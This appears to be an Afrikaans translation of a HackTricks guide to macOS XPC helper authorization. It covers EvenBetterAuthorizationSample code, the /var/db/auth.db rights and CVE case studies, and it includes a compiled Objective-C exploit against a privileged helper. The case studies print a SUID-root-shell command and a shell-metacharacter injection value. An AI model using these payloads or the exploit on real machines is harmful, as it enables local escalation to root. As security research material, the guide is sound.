# <span class="translation-source-anchor" id="macos-xpc-authorization"></span>macOS XPC-magtiging

{{#include ../../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="xpc-authorization"></span>XPC-magtiging

Apple bied ook ’n ander manier om te verifieer of die verbindende proses **toestemming het om ’n blootgestelde XPC-metode aan te roep**.<sup>[[2]](#references)</sup>

Wanneer ’n toepassing **aksies as ’n bevoorregte gebruiker moet uitvoer**, installeer dit gewoonlik ’n HelperTool as ’n XPC-diens wat as root loop en vanuit die toepassing aangeroep kan word om daardie aksies uit te voer, eerder as om die toepassing as ’n bevoorregte gebruiker te laat loop. Die toepassing wat die diens aanroep, moet egter voldoende magtiging hê.

### <span class="translation-source-anchor" id="shouldacceptnewconnection-always-yes"></span>ShouldAcceptNewConnection altyd YES

’n Voorbeeld kan gevind word in [EvenBetterAuthorizationSample](https://github.com/brenwell/EvenBetterAuthorizationSample). In `App/AppDelegate.m` probeer dit om aan die **te koppel** **HelperTool**. En in `HelperTool/HelperTool.m` sal die funksie **`shouldAcceptNewConnection`** **nie enige** van die vereistes wat hierbo aangedui is, nagaan nie. Dit sal altyd YES teruggee:<sup>[[1]](#references)</sup>

```objectivec
- (BOOL)listener:(NSXPCListener *)listener shouldAcceptNewConnection:(NSXPCConnection *)newConnection
    // Called by our XPC listener when a new connection comes in.  We configure the connection
    // with our protocol and ourselves as the main object.
{
    assert(listener == self.listener);
    #pragma unused(listener)
    assert(newConnection != nil);

    newConnection.exportedInterface = [NSXPCInterface interfaceWithProtocol:@protocol(HelperToolProtocol)];
    newConnection.exportedObject = self;
    [newConnection resume];

    return YES;
}
```

Vir meer inligting oor hoe om hierdie kontrole behoorlik op te stel:


{{#ref}}
macos-xpc-connecting-process-check/
{{#endref}}

### <span class="translation-source-anchor" id="application-rights"></span>Toepassingsregte

Daar vind egter wel **magtiging plaas wanneer ’n metode van die HelperTool aangeroep word**.

Die funksie **`applicationDidFinishLaunching`** in `App/AppDelegate.m` skep ’n leë magtigingsverwysing nadat die toepassing begin het. Dit behoort altyd te werk.\
Daarna sal dit probeer om **regte by te voeg** tot daardie magtigingsverwysing deur `setupAuthorizationRights` aan te roep:

```objectivec
- (void)applicationDidFinishLaunching:(NSNotification *)note
{
    [...]
    err = AuthorizationCreate(NULL, NULL, 0, &self->_authRef);
    if (err == errAuthorizationSuccess) {
        err = AuthorizationMakeExternalForm(self->_authRef, &extForm);
    }
    if (err == errAuthorizationSuccess) {
        self.authorization = [[NSData alloc] initWithBytes:&extForm length:sizeof(extForm)];
    }
    assert(err == errAuthorizationSuccess);

    // If we successfully connected to Authorization Services, add definitions for our default
    // rights (unless they're already in the database).

    if (self->_authRef) {
        [Common setupAuthorizationRights:self->_authRef];
    }

    [self.window makeKeyAndOrderFront:self];
}
```

Die funksie `setupAuthorizationRights` in `Common/Common.m` stoor die toepassing se regte in die magtigingsdatabasis `/var/db/auth.db`. Let daarop dat dit slegs die regte sal byvoeg wat nog nie in die databasis is nie:

```objectivec
+ (void)setupAuthorizationRights:(AuthorizationRef)authRef
    // See comment in header.
{
    assert(authRef != NULL);
    [Common enumerateRightsUsingBlock:^(NSString * authRightName, id authRightDefault, NSString * authRightDesc) {
        OSStatus    blockErr;

        // First get the right.  If we get back errAuthorizationDenied that means there's
        // no current definition, so we add our default one.

        blockErr = AuthorizationRightGet([authRightName UTF8String], NULL);
        if (blockErr == errAuthorizationDenied) {
            blockErr = AuthorizationRightSet(
                authRef,                                    // authRef
                [authRightName UTF8String],                 // rightName
                (__bridge CFTypeRef) authRightDefault,      // rightDefinition
                (__bridge CFStringRef) authRightDesc,       // descriptionKey
                NULL,                                       // bundle (NULL implies main bundle)
                CFSTR("Common")                             // localeTableName
            );
            assert(blockErr == errAuthorizationSuccess);
        } else {
            // A right already exists (err == noErr) or any other error occurs, we
            // assume that it has been set up in advance by the system administrator or
            // this is the second time we've run.  Either way, there's nothing more for
            // us to do.
        }
    }];
}
```

Die funksie `enumerateRightsUsingBlock` word gebruik om die toepassing se toestemmings te verkry, wat in `commandInfo` gedefinieer is:

```objectivec
static NSString * kCommandKeyAuthRightName    = @"authRightName";
static NSString * kCommandKeyAuthRightDefault = @"authRightDefault";
static NSString * kCommandKeyAuthRightDesc    = @"authRightDescription";

+ (NSDictionary *)commandInfo
{
    static dispatch_once_t sOnceToken;
    static NSDictionary *  sCommandInfo;

    dispatch_once(&sOnceToken, ^{
        sCommandInfo = @{
            NSStringFromSelector(@selector(readLicenseKeyAuthorization:withReply:)) : @{
                kCommandKeyAuthRightName    : @"com.example.apple-samplecode.EBAS.readLicenseKey",
                kCommandKeyAuthRightDefault : @kAuthorizationRuleClassAllow,
                kCommandKeyAuthRightDesc    : NSLocalizedString(
                    @"EBAS is trying to read its license key.",
                    @"prompt shown when user is required to authorize to read the license key"
                )
            },
            NSStringFromSelector(@selector(writeLicenseKey:authorization:withReply:)) : @{
                kCommandKeyAuthRightName    : @"com.example.apple-samplecode.EBAS.writeLicenseKey",
                kCommandKeyAuthRightDefault : @kAuthorizationRuleAuthenticateAsAdmin,
                kCommandKeyAuthRightDesc    : NSLocalizedString(
                    @"EBAS is trying to write its license key.",
                    @"prompt shown when user is required to authorize to write the license key"
                )
            },
            NSStringFromSelector(@selector(bindToLowNumberPortAuthorization:withReply:)) : @{
                kCommandKeyAuthRightName    : @"com.example.apple-samplecode.EBAS.startWebService",
                kCommandKeyAuthRightDefault : @kAuthorizationRuleClassAllow,
                kCommandKeyAuthRightDesc    : NSLocalizedString(
                    @"EBAS is trying to start its web service.",
                    @"prompt shown when user is required to authorize to start the web service"
                )
            }
        };
    });
    return sCommandInfo;
}

+ (NSString *)authorizationRightForCommand:(SEL)command
    // See comment in header.
{
    return [self commandInfo][NSStringFromSelector(command)][kCommandKeyAuthRightName];
}

+ (void)enumerateRightsUsingBlock:(void (^)(NSString * authRightName, id authRightDefault, NSString * authRightDesc))block
    // Calls the supplied block with information about each known authorization right..
{
    [self.commandInfo enumerateKeysAndObjectsUsingBlock:^(id key, id obj, BOOL *stop) {
        #pragma unused(key)
        #pragma unused(stop)
        NSDictionary *  commandDict;
        NSString *      authRightName;
        id              authRightDefault;
        NSString *      authRightDesc;

        // If any of the following asserts fire it's likely that you've got a bug
        // in sCommandInfo.

        commandDict = (NSDictionary *) obj;
        assert([commandDict isKindOfClass:[NSDictionary class]]);

        authRightName = [commandDict objectForKey:kCommandKeyAuthRightName];
        assert([authRightName isKindOfClass:[NSString class]]);

        authRightDefault = [commandDict objectForKey:kCommandKeyAuthRightDefault];
        assert(authRightDefault != nil);

        authRightDesc = [commandDict objectForKey:kCommandKeyAuthRightDesc];
        assert([authRightDesc isKindOfClass:[NSString class]]);

        block(authRightName, authRightDefault, authRightDesc);
    }];
}
```

Dit beteken dat die toestemmings wat in `commandInfo` verklaar is, aan die einde van hierdie proses in `/var/db/auth.db` gestoor sal wees. Vir **elke metode** wat **stawing vereis**, bevat die databasis die **toestemmingsnaam** en **`kCommandKeyAuthRightDefault`**. Laasgenoemde **dui aan wie hierdie reg kan verkry**.<sup>[[1]](#references)</sup>

Daar is verskillende omvanginstellings om aan te dui wie toegang tot ’n reg het. Sommige daarvan word in [AuthorizationDB.h](https://github.com/aosm/Security/blob/master/Security/libsecurity_authorization/lib/AuthorizationDB.h) gedefinieer (jy kan [hulle almal hier vind](https://www.dssw.co.uk/reference/authorization-rights/)), maar as ’n opsomming:<sup>[[9]](#references)[[10]](#references)</sup>

<table><thead><tr><th width="284.3333333333333">Naam</th><th width="165">Waarde</th><th>Beskrywing</th></tr></thead><tbody><tr><td><code>kAuthorizationRuleClassAllow</code></td><td><code>allow</code></td><td>Enigiemand</td></tr><tr><td><code>kAuthorizationRuleClassDeny</code></td><td><code>deny</code></td><td>Niemand</td></tr><tr><td><code>kAuthorizationRuleIsAdmin</code></td><td><code>is-admin</code></td><td>Die huidige gebruiker moet ’n admin wees (binne die admin-groep)</td></tr><tr><td><code>kAuthorizationRuleAuthenticateAsSessionUser</code></td><td><code>authenticate-session-owner</code></td><td>Vra die gebruiker om te staaf.</td></tr><tr><td><code>kAuthorizationRuleAuthenticateAsAdmin</code></td><td><code>authenticate-admin</code></td><td>Vra die gebruiker om te staaf. Hy moet ’n admin wees (binne die admin-groep)</td></tr><tr><td><code>kAuthorizationRightRule</code></td><td><code>rule</code></td><td>Spesifiseer reëls</td></tr><tr><td><code>kAuthorizationComment</code></td><td><code>comment</code></td><td>Spesifiseer ’n paar bykomende opmerkings aan die regterkant</td></tr></tbody></table>

### <span class="translation-source-anchor" id="rights-verification"></span>Verifikasie van regte

In `HelperTool/HelperTool.m` kontroleer die funksie **`readLicenseKeyAuthorization`** of die aanroeper gemagtig is om **so ’n metode uit te voer** deur die funksie **`checkAuthorization`** aan te roep. Hierdie funksie kontroleer of die **authData** wat deur die aanroepende proses gestuur is, die **korrekte formaat** het, en kontroleer dan **wat nodig is om die reg** te verkry om die spesifieke metode aan te roep. As alles goed gaan, sal die **teruggestuurde `error` `nil`** wees:

```objectivec
- (NSError *)checkAuthorization:(NSData *)authData command:(SEL)command
{
    [...]

    // First check that authData looks reasonable.

    error = nil;
    if ( (authData == nil) || ([authData length] != sizeof(AuthorizationExternalForm)) ) {
        error = [NSError errorWithDomain:NSOSStatusErrorDomain code:paramErr userInfo:nil];
    }

    // Create an authorization ref from that the external form data contained within.

    if (error == nil) {
        err = AuthorizationCreateFromExternalForm([authData bytes], &authRef);

        // Authorize the right associated with the command.

        if (err == errAuthorizationSuccess) {
            AuthorizationItem   oneRight = { NULL, 0, NULL, 0 };
            AuthorizationRights rights   = { 1, &oneRight };

            oneRight.name = [[Common authorizationRightForCommand:command] UTF8String];
            assert(oneRight.name != NULL);

            err = AuthorizationCopyRights(
                authRef,
                &rights,
                NULL,
                kAuthorizationFlagExtendRights | kAuthorizationFlagInteractionAllowed,
                NULL
            );
        }
        if (err != errAuthorizationSuccess) {
            error = [NSError errorWithDomain:NSOSStatusErrorDomain code:err userInfo:nil];
        }
    }

    if (authRef != NULL) {
        junk = AuthorizationFree(authRef, 0);
        assert(junk == errAuthorizationSuccess);
    }

    return error;
}
```

Om **die vereistes na te gaan om die reg te verkry** om daardie metode aan te roep, kontroleer `authorizationRightForCommand` die vroeër genoemde **`commandInfo`** -objek. Dit roep dan **`AuthorizationCopyRights`** aan om te kontroleer **of die oproeper die regte het** om die funksie aan te roep (let daarop dat die vlae interaksie met die gebruiker toelaat).<sup>[[1]](#references)[[3]](#references)</sup>

In hierdie geval is `kCommandKeyAuthRightDefault` vir die aanroep van die funksie `readLicenseKeyAuthorization` gedefinieer as `@kAuthorizationRuleClassAllow`. Dus **kan enigiemand dit aanroep**.

### <span class="translation-source-anchor" id="db-information"></span>Databasisinligting

Daar is genoem dat hierdie inligting in `/var/db/auth.db` gestoor word. Jy kan al die gestoorde reëls lys met:

```sql
sudo sqlite3 /var/db/auth.db
SELECT name FROM rules;
SELECT name FROM rules WHERE name LIKE '%safari%';
```

Daarna kan jy lees wie toegang tot die reg het met:

```bash
security authorizationdb read com.apple.safaridriver.allow
```

### <span class="translation-source-anchor" id="permissive-rights"></span>Toegeeflike regte

Jy kan **al die toestemmingskonfigurasies** [**hier vind**](https://www.dssw.co.uk/reference/authorization-rights/), maar die kombinasies wat nie gebruikerinteraksie vereis nie, is:<sup>[[10]](#references)</sup>

1. **'verifieer-gebruiker': 'vals'**
   - Dit is die mees direkte sleutel. Indien dit op `false` gestel is, beteken dit dat ’n gebruiker nie verifikasie hoef te verskaf om hierdie reg te verkry nie.
   - Dit word **in kombinasie met een van die 2 hieronder gebruik, of dui ’n groep aan** waaraan die gebruiker moet behoort.
2. **'allow-root': 'waar'**
   - Indien ’n gebruiker as die wortelgebruiker werk (wat verhoogde toestemmings het), en hierdie sleutel op `true` gestel is, kan die wortelgebruiker moontlik hierdie reg verkry sonder verdere verifikasie. Om egter die status van wortelgebruiker te verkry, vereis gewoonlik reeds verifikasie; dit is dus vir die meeste gebruikers nie ’n scenario van “geen verifikasie” nie.
3. **'sessie-eienaar': 'waar'**
   - Indien dit op `true` gestel is, kry die sessie-eienaar (die gebruiker wat tans aangemeld is) outomaties hierdie reg. Dit kan bykomende verifikasie omseil indien die gebruiker reeds aangemeld is.
4. **'shared': 'waar'**
   - Hierdie sleutel verleen nie regte sonder verifikasie nie. Indien dit eerder op `true` gestel is, beteken dit dat die reg, nadat dit geverifieer is, tussen verskeie prosesse gedeel kan word sonder dat elkeen weer hoef te verifieer. Maar om die reg aanvanklik toe te ken, sal steeds verifikasie vereis, tensy dit met ander sleutels soos `'authenticate-user': 'false'` gekombineer word.

Jy kan [**hierdie skrip gebruik**](https://gist.github.com/carlospolop/96ecb9e385a4667b9e40b24e878652f9) om die interessante regte te kry:

```bash
Rights with 'authenticate-user': 'false':
is-admin (admin), is-admin-nonshared (admin), is-appstore (_appstore), is-developer (_developer), is-lpadmin (_lpadmin), is-root (run as root), is-session-owner (session owner), is-webdeveloper (_webdeveloper), system-identity-write-self (session owner), system-install-iap-software (run as root), system-install-software-iap (run as root)

Rights with 'allow-root': 'true':
com-apple-aosnotification-findmymac-remove, com-apple-diskmanagement-reservekek, com-apple-openscripting-additions-send, com-apple-reportpanic-fixright, com-apple-servicemanagement-blesshelper, com-apple-xtype-fontmover-install, com-apple-xtype-fontmover-remove, com-apple-dt-instruments-process-analysis, com-apple-dt-instruments-process-kill, com-apple-pcastagentconfigd-wildcard, com-apple-trust-settings-admin, com-apple-wifivelocity, com-apple-wireless-diagnostics, is-root, system-install-iap-software, system-install-software, system-install-software-iap, system-preferences, system-preferences-accounts, system-preferences-datetime, system-preferences-energysaver, system-preferences-network, system-preferences-printing, system-preferences-security, system-preferences-sharing, system-preferences-softwareupdate, system-preferences-startupdisk, system-preferences-timemachine, system-print-operator, system-privilege-admin, system-services-networkextension-filtering, system-services-networkextension-vpn, system-services-systemconfiguration-network, system-sharepoints-wildcard

Rights with 'session-owner': 'true':
authenticate-session-owner, authenticate-session-owner-or-admin, authenticate-session-user, com-apple-safari-allow-apple-events-to-run-javascript, com-apple-safari-allow-javascript-in-smart-search-field, com-apple-safari-allow-unsigned-app-extensions, com-apple-safari-install-ephemeral-extensions, com-apple-safari-show-credit-card-numbers, com-apple-safari-show-passwords, com-apple-icloud-passwordreset, com-apple-icloud-passwordreset, is-session-owner, system-identity-write-self, use-login-window-ui
```

### <span class="translation-source-anchor" id="authorization-bypass-case-studies"></span>Gevallestudies oor die omseiling van magtiging

- **CVE-2025-65842 – Acustica Audio Aquarius HelperTool**: Die bevoorregte Mach-diens `com.acustica.HelperTool` aanvaar elke verbinding, en sy `checkAuthorization:`-roetine roep `AuthorizationCopyRights(NULL, …)` aan, dus slaag enige blob van 32 grepe. `executeCommand:authorization:withReply:` voer dan aanvallerbeheerde komma-geskeide stringe as wortel in `NSTask` in, wat loonvragte soos die volgende moontlik maak:

```bash
"/bin/sh,-c,cp /bin/bash /tmp/rootbash && chmod +s /tmp/rootbash"
```

skep maklik ’n SUID-root-dop. Besonderhede in [hierdie skrywe](https://almightysec.com/helpertool-xpc-service-local-privilege-escalation/).<sup>[[6]](#references)</sup>
- **CVE-2025-55076 – Plugin Alliance InstallationHelper**: Die luisteraar gee altyd YES terug, en dieselfde NULL `AuthorizationCopyRights`-patroon verskyn in `checkAuthorization:`. Metode `exchangeAppWithReply:` voeg aanvallerinvoer twee keer by ’n `system()`-string, dus kan die inspuiting van dopmetakarakters in `appPath` (bv. `"/Applications/Test.app";chmod 4755 /tmp/rootbash;`) wortelkode-uitvoering via die Mach-diens `com.plugin-alliance.pa-installationhelper` moontlik maak. Meer inligting [hier](https://almightysec.com/Plugin-Alliance-HelperTool-XPC-Service-Local-Privilege-Escalation/).<sup>[[7]](#references)</sup>
- **CVE-2024-4395 – Jamf Compliance Editor-helper**: Deur ’n oudit uit te voer, word `/Library/LaunchDaemons/com.jamf.complianceeditor.helper.plist` laat val, word die Mach-diens `com.jamf.complianceeditor.helper` blootgestel, en word `-executeScriptAt:arguments:then:` uitgevoer sonder om die oproeper se `AuthorizationExternalForm` of kodehandtekening te verifieer. ’n Eenvoudige uitbuiting skep met `AuthorizationCreate` ’n leë verwysing, koppel met `[[NSXPCConnection alloc] initWithMachServiceName:options:NSXPCConnectionPrivileged]`, en roep die metode aan om willekeurige binaries as root uit te voer. Volledige notas oor die omgekeerde ontleding (plus PoC) in [Mykola Grymalyuk se skrywe](https://khronokernel.com/macos/2024/05/01/CVE-2024-4395.html).<sup>[[4]](#references)</sup>
- **CVE-2025-25251 – FortiClient Mac-helper**: FortiClient Mac 7.0.0–7.0.14, 7.2.0–7.2.8 en 7.4.0–7.4.2 het vervalste XPC-boodskappe aanvaar wat ’n bevoorregte helper bereik het wat nie magtigingsbeheer gehad het nie. Omdat die helper sy eie bevoorregte `AuthorizationRef` vertrou het, kon enige plaaslike gebruiker wat boodskappe aan die diens kon stuur, dit dwing om willekeurige konfigurasieveranderinge of opdragte as root uit te voer. Besonderhede in [SentinelOne se adviesopsomming](https://www.sentinelone.com/vulnerability-database/cve-2025-25251/).<sup>[[5]](#references)</sup>

#### <span class="translation-source-anchor" id="rapid-triage-tips"></span>Wenke vir vinnige triage

- Wanneer ’n toepassing beide ’n GUI en helper insluit, vergelyk hul kodevereistes en kyk of `shouldAcceptNewConnection` die luisteraar met `-setCodeSigningRequirement:` beveilig (of `SecCodeCopySigningInformation` valideer). Ontbrekende kontroles lei dikwels tot CWE-863-scenario’s soos die Jamf-geval. ’n Vinnige kykie lyk so:

```bash
codesign --display --requirements - /Applications/Jamf\ Compliance\ Editor.app
```

- Vergelyk wat die helper *dink* hy magtig met wat die kliënt aanlewer. Wanneer jy die kode omgekeerd ontleed, stel ’n breekpunt by `AuthorizationCopyRights` en bevestig dat die `AuthorizationRef` van `AuthorizationCreateFromExternalForm` afkomstig is (deur die kliënt verskaf) en nie van die helper se eie bevoorregte konteks nie; anders het jy waarskynlik ’n CWE-863-patroon gevind wat soortgelyk is aan die gevalle hierbo.

## <span class="translation-source-anchor" id="reversing-authorization"></span>Omgekeerde ontleding van magtiging

### <span class="translation-source-anchor" id="checking-if-evenbetterauthorization-is-used"></span>Kontroleer of EvenBetterAuthorization gebruik word

As jy die funksie vind: **`[HelperTool checkAuthorization:command:]`** , gebruik die proses waarskynlik die voorheen genoemde skema vir magtiging:

<figure><img src="../../../../../images/image (42).png" alt=""><figcaption></figcaption></figure>

As hierdie funksie API’s soos `AuthorizationCreateFromExternalForm`, `authorizationRightForCommand`, `AuthorizationCopyRights` en `AuthorizationFree` aanroep, gebruik dit die [**EvenBetterAuthorizationSample**](https://github.com/brenwell/EvenBetterAuthorizationSample/blob/e1052a1855d3a5e56db71df5f04e790bfd4389c4/HelperTool/HelperTool.m#L101-L154)-patroon.

Gaan **`/var/db/auth.db`** na om te sien of dit moontlik is om toestemming te kry om een of ander bevoorregte handeling sonder gebruikerinteraksie aan te roep.

### <span class="translation-source-anchor" id="protocol-communication"></span>Protokolkommunikasie

Vervolgens moet jy die protokolskema vind om kommunikasie met die XPC-diens te kan bewerkstellig.

Die funksie **`shouldAcceptNewConnection`** dui die protokol aan wat uitgevoer word:

<figure><img src="../../../../../images/image (44).png" alt=""><figcaption></figcaption></figure>

In hierdie geval is dit dieselfde as in EvenBetterAuthorizationSample, [**kyk na hierdie reël**](https://github.com/brenwell/EvenBetterAuthorizationSample/blob/e1052a1855d3a5e56db71df5f04e790bfd4389c4/HelperTool/HelperTool.m#L94).

As ons die naam van die gebruikte protokol ken, is dit moontlik om **die kopdefinisie daarvan uit te dump** met:

```bash
class-dump /Library/PrivilegedHelperTools/com.example.HelperTool

[...]
@protocol HelperToolProtocol
- (void)overrideProxySystemWithAuthorization:(NSData *)arg1 setting:(NSDictionary *)arg2 reply:(void (^)(NSError *))arg3;
- (void)revertProxySystemWithAuthorization:(NSData *)arg1 restore:(BOOL)arg2 reply:(void (^)(NSError *))arg3;
- (void)legacySetProxySystemPreferencesWithAuthorization:(NSData *)arg1 enabled:(BOOL)arg2 host:(NSString *)arg3 port:(NSString *)arg4 reply:(void (^)(NSError *, BOOL))arg5;
- (void)getVersionWithReply:(void (^)(NSString *))arg1;
- (void)connectWithEndpointReply:(void (^)(NSXPCListenerEndpoint *))arg1;
@end
[...]
```

Laastens moet ons net die **naam van die blootgestelde Mach-diens** ken om daarmee kommunikasie tot stand te bring. Daar is verskeie maniere om dit te vind:

- In die **`[HelperTool init]`** , waar jy kan sien watter Mach-diens gebruik word:

<figure><img src="../../../../../images/image (41).png" alt=""><figcaption></figcaption></figure>

- In die launchd-plist:

```xml
cat /Library/LaunchDaemons/com.example.HelperTool.plist

[...]

	<key>MachServices</key>
	<dict>
		<key>com.example.HelperTool</key>
		<true/>
	</dict>
[...]
```

### <span class="translation-source-anchor" id="exploit-example"></span>Uitbuitingsvoorbeeld

In hierdie voorbeeld word die volgende geskep:

- Die definisie van die protokol met die funksies
- ’n Leë magtiging om toegang mee aan te vra
- ’n Verbinding met die XPC-diens
- ’n Aanroep van die funksie as die verbinding suksesvol was

```objectivec
// gcc -framework Foundation -framework Security expl.m -o expl

#import <Foundation/Foundation.h>
#import <Security/Security.h>

// Define a unique service name for the XPC helper
static NSString* XPCServiceName = @"com.example.XPCHelper";

// Define the protocol for the helper tool
@protocol XPCHelperProtocol
- (void)applyProxyConfigWithAuthorization:(NSData *)authData settings:(NSDictionary *)settings reply:(void (^)(NSError *))callback;
- (void)resetProxyConfigWithAuthorization:(NSData *)authData restoreDefault:(BOOL)shouldRestore reply:(void (^)(NSError *))callback;
- (void)legacyConfigureProxyWithAuthorization:(NSData *)authData enabled:(BOOL)isEnabled host:(NSString *)hostAddress port:(NSString *)portNumber reply:(void (^)(NSError *, BOOL))callback;
- (void)fetchVersionWithReply:(void (^)(NSString *))callback;
- (void)establishConnectionWithReply:(void (^)(NSXPCListenerEndpoint *))callback;
@end

int main(void) {
    NSData *authData;
    OSStatus status;
    AuthorizationExternalForm authForm;
    AuthorizationRef authReference = {0};
    NSString *proxyAddress = @"127.0.0.1";
    NSString *proxyPort = @"4444";
    Boolean isProxyEnabled = true;

    // Create an empty authorization reference
    status = AuthorizationCreate(NULL, kAuthorizationEmptyEnvironment, kAuthorizationFlagDefaults, &authReference);
    const char* errorMsg = CFStringGetCStringPtr(SecCopyErrorMessageString(status, nil), kCFStringEncodingMacRoman);
    NSLog(@"OSStatus: %s", errorMsg);

    // Convert the authorization reference to an external form
    if (status == errAuthorizationSuccess) {
        status = AuthorizationMakeExternalForm(authReference, &authForm);
        errorMsg = CFStringGetCStringPtr(SecCopyErrorMessageString(status, nil), kCFStringEncodingMacRoman);
        NSLog(@"OSStatus: %s", errorMsg);
    }

    // Convert the external form to NSData for transmission
    if (status == errAuthorizationSuccess) {
        authData = [[NSData alloc] initWithBytes:&authForm length:sizeof(authForm)];
        errorMsg = CFStringGetCStringPtr(SecCopyErrorMessageString(status, nil), kCFStringEncodingMacRoman);
        NSLog(@"OSStatus: %s", errorMsg);
    }

    // Ensure the authorization was successful
    assert(status == errAuthorizationSuccess);

    // Establish an XPC connection
    NSString *serviceName = XPCServiceName;
    NSXPCConnection *xpcConnection = [[NSXPCConnection alloc] initWithMachServiceName:serviceName options:0x1000];
    NSXPCInterface *xpcInterface = [NSXPCInterface interfaceWithProtocol:@protocol(XPCHelperProtocol)];
    [xpcConnection setRemoteObjectInterface:xpcInterface];
    [xpcConnection resume];

    // Handle errors for the XPC connection
    id remoteProxy = [xpcConnection remoteObjectProxyWithErrorHandler:^(NSError *error) {
        NSLog(@"[-] Connection error");
        NSLog(@"[-] Error: %@", error);
    }];

    // Log the remote proxy and connection objects
    NSLog(@"Remote Proxy: %@", remoteProxy);
    NSLog(@"XPC Connection: %@", xpcConnection);

    // Use the legacy method to configure the proxy
    [remoteProxy legacyConfigureProxyWithAuthorization:authData enabled:isProxyEnabled host:proxyAddress port:proxyPort reply:^(NSError *error, BOOL success) {
        NSLog(@"Response: %@", error);
    }];

    // Allow some time for the operation to complete
    [NSThread sleepForTimeInterval:10.0f];

    NSLog(@"Finished!");
}
```

## <span class="translation-source-anchor" id="other-xpc-privilege-helpers-abused"></span>Ander misbruikte XPC-hulpmiddels vir voorregte

- [https://blog.securelayer7.net/applied-endpointsecurity-framework-previlege-escalation/?utm_source=pocket_shared](https://blog.securelayer7.net/applied-endpointsecurity-framework-previlege-escalation/?utm_source=pocket_shared)<sup>[[8]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Verwysings

- [1] [Apple-ontwikkelaar — EvenBetterAuthorizationSample](https://developer.apple.com/library/archive/samplecode/EvenBetterAuthorizationSample/Introduction/Intro.html) ([spieël op GitHub](https://github.com/brenwell/EvenBetterAuthorizationSample))
- [2] [Apple-ontwikkelaar — Magtigingsdienste](https://developer.apple.com/documentation/security/authorization-services)
- [3] [Apple-ontwikkelaar — `AuthorizationCopyRights`](https://developer.apple.com/documentation/security/authorizationcopyrights(_:_:_:_:_:))
- [4] [CVE-2024-4395: Voorregte-eskalasie in Jamf Compliance Editor](https://khronokernel.com/macos/2024/05/01/CVE-2024-4395.html)
- [5] [CVE-2025-25251: Voorregte-eskalasie-kwesbaarheid in FortiClient vir Mac](https://www.sentinelone.com/vulnerability-database/cve-2025-25251/)
- [6] [CVE-2025-65842 – Plaaslike voorregte-eskalasie in die Acustica Audio HelperTool XPC-diens in Aquarius Desktop op macOS](https://almightysec.com/helpertool-xpc-service-local-privilege-escalation/)
- [7] [CVE-2025-55076 – Plaaslike voorregte-eskalasie in die Plugin Alliance InstallationHelper XPC-diens](https://almightysec.com/Plugin-Alliance-HelperTool-XPC-Service-Local-Privilege-Escalation/)
- [8] [CVE-2019-8805: Voorregte-eskalasie in Apple se EndpointSecurity-raamwerk (SecureLayer7)](https://blog.securelayer7.net/applied-endpointsecurity-framework-previlege-escalation/?utm_source=pocket_shared)
- [9] [Apple-oopbron — AuthorizationDB.h](https://github.com/aosm/Security/blob/master/Security/libsecurity_authorization/lib/AuthorizationDB.h)
- [10] [Verwysing vir magtigingsregte (dssw.co.uk)](https://www.dssw.co.uk/reference/authorization-rights/)

{{#include ../../../../../banners/hacktricks-training.md}}
